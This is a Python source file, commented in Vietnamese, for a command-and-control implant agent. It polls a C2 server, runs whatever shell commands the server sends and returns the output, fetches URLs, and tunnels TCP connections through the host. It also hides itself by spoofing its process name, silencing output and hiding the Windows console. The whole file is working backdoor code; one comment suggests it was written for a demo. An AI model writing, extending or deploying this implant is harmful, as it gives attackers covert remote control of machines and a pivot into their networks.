import os
import sys
import ctypes
import builtins
if sys.stdout is None:              # pythonw / không console
    sys.stdout = open(os.devnull, "w")
if sys.stderr is None:
    sys.stderr = open(os.devnull, "w")
try:                                # Windows cmd/pipe hay cp1252/cp1258 -> ép UTF-8, khỏi UnicodeEncodeError
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    sys.stderr.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

# --- stealth: QUIET tắt print; PROC_NAME giả /proc/<pid>/comm trên Linux (15 ký tự) ---
if os.environ.get("QUIET"):
    builtins.print = lambda *a, **k: None
_name = os.environ.get("PROC_NAME")
if _name and sys.platform.startswith("linux"):
    try:
        ctypes.CDLL(None).prctl(15, _name.encode()[:15], 0, 0, 0)   # PR_SET_NAME
    except Exception:
        pass
elif sys.platform == "win32" and os.environ.get("HIDE_CONSOLE"):
    # Windows chỉ giấu cửa sổ console khi đặt HIDE_CONSOLE=1 (đừng giấu khi demo)
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except Exception:
        pass
# --- end ---
import urllib.request
import urllib.error
import json
import time
import uuid
import base64
import socket
import select
import subprocess

import discover

SERVER_URL = os.environ.get("SERVER_URL", "http://192.168.1.19:18443/")   # IP cố định của máy server — đổi env SERVER_URL nếu khác
AUTO = (not SERVER_URL) or SERVER_URL.lower() == "auto"
TOKEN = os.environ.get("TOKEN", "LAPTOP-TOKEN-999")


def discover_server():
    r = discover.find(TOKEN)
    if not r:
        return ""
    url = f"http://{r['host']}:{r['c2_port']}/"
    print(f"[DISCOVER] Thấy C2 tại {url[:-1]} | proxy -x http://{r['host']}:{r.get('proxy_port', '')}")
    return url


if AUTO:
    SERVER_URL = discover_server()
SID = str(uuid.uuid4())[:8]
IDLE_INTERVAL = 1.0                     # giây giữa 2 lần hỏi server khi rảnh
TUNNEL_INTERVAL = 0.02                  # giây giữa 2 lần hỏi khi đang có tunnel mở

# Bỏ qua biến môi trường http_proxy/https_proxy: agent tự nối thẳng ra mạng ngoài
opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def fetch(url):
    """Agent tự nối ra mạng ngoài tải URL http:// (dùng cho proxy GET)."""
    try:
        with opener.open(url, timeout=8) as resp:
            body = resp.read(2 * 1024 * 1024)
            return {
                "status": resp.status,
                "content_type": resp.headers.get("Content-Type", "application/octet-stream"),
                "body_b64": base64.b64encode(body).decode("ascii"),
            }
    except Exception as e:
        return {
            "status": 502,
            "content_type": "text/plain; charset=utf-8",
            "body_b64": base64.b64encode(f"Loi khi agent tai {url}: {e}".encode("utf-8")).decode("ascii"),
        }


def close_sock(socks, cid):
    s = socks.pop(cid, None)
    if s is not None:
        try:
            s.close()
        except OSError:
            pass


print(f"Agent HTTP khởi động | TOKEN={TOKEN} | SID={SID}")

counter = 1
pending = None      # kết quả fetch của task, gửi kèm ở lần POST kế tiếp
socks = {}          # cid -> socket đang chuyển tiếp byte thô (cho CONNECT https)
outbox = []         # frame agent gửi lên server (data/close của tunnel)

while True:
    if AUTO and not SERVER_URL:
        SERVER_URL = discover_server()
        if not SERVER_URL:
            print("[DISCOVER] Chưa thấy C2, thử lại sau 2s...")
            time.sleep(2)
            continue

    # 1) Đọc dữ liệu đích trả về (target -> server)
    for cid in list(socks):
        s = socks[cid]
        try:
            r, _, _ = select.select([s], [], [], 0)
            if not r:
                continue
            data = s.recv(16384)
        except (BlockingIOError, InterruptedError):
            continue
        except OSError:
            data = b""
        if data:
            outbox.append({"cid": cid, "data": base64.b64encode(data).decode("ascii")})
        else:
            close_sock(socks, cid)
            outbox.append({"cid": cid, "op": "close"})

    payload = {
        "token": TOKEN,
        "sid": SID,
        "msg": f"Tín hiệu số #{counter}",
        "down": outbox,
    }
    if pending is not None:
        payload["result"] = pending
        pending = None

    req = urllib.request.Request(
        SERVER_URL,
        data=json.dumps(payload).encode("utf-8"),
        headers={"Content-Type": "application/json"},
        method="POST"
    )

    try:
        with opener.open(req, timeout=10) as resp:
            result = json.loads(resp.read().decode("utf-8"))
            outbox = []          # đã gửi thành công
            if not socks:
                print(f"[OK - HTTP] Đã gửi #{counter} | Buffer trên Server: {result['buffer_size']}")
            counter += 1

            has_task = False
            task = result.get("task")
            if task:
                if task.get("cmd"):
                    print(f"[TASK] Server nhờ chạy lệnh: {task['cmd']}")
                    try:
                        r = subprocess.run(task["cmd"], shell=True, capture_output=True, timeout=20)
                        pending = {"status": r.returncode, "content_type": "text/plain; charset=utf-8",
                                   "body_b64": base64.b64encode(r.stdout + r.stderr).decode("ascii")}
                    except Exception as e:
                        pending = {"status": 500, "content_type": "text/plain; charset=utf-8",
                                   "body_b64": base64.b64encode(str(e).encode("utf-8", "replace")).decode("ascii")}
                    print(f"[TASK] Lệnh xong, rc={pending['status']} -> gửi trả ở request kế tiếp")
                else:
                    print(f"[TASK] Server nhờ tải {task['url']} -> agent ra mạng ngoài lấy...")
                    pending = fetch(task["url"])
                    print(f"[TASK] Xong, status={pending['status']} -> gửi trả ở request kế tiếp")
                has_task = True

            # 2) Xử lý frame server gửi xuống cho tunnel CONNECT
            for f in result.get("frames", []):
                cid, op = f["cid"], f["op"]
                if op == "open":
                    try:
                        socks[cid] = socket.create_connection((f["host"], f["port"]), timeout=5)
                        print(f"[TUNNEL] Mở {f['host']}:{f['port']} (cid={cid})")
                    except OSError as e:
                        print(f"[TUNNEL] Mở {f['host']}:{f['port']} lỗi: {e}")
                        outbox.append({"cid": cid, "op": "close"})
                elif op == "data":
                    s = socks.get(cid)
                    if s is not None:
                        try:
                            s.sendall(base64.b64decode(f["data"]))
                        except OSError:
                            close_sock(socks, cid)
                            outbox.append({"cid": cid, "op": "close"})
                elif op == "close":
                    close_sock(socks, cid)

            if has_task:
                continue      # gửi kết quả ngay, không chờ hết IDLE_INTERVAL
    except urllib.error.URLError as e:
        print(f"[MẤT MẠNG] Kết nối C2 bị đứt ({e.reason}), thử lại sau {IDLE_INTERVAL}s...")
        if AUTO:
            SERVER_URL = ""          # vòng sau discover lại (IP server có thể đổi)
    except (socket.timeout, TimeoutError, ConnectionError, OSError) as e:
        print(f"[LỖI KẾT NỐI] {e}")

    time.sleep(TUNNEL_INTERVAL if socks else IDLE_INTERVAL)
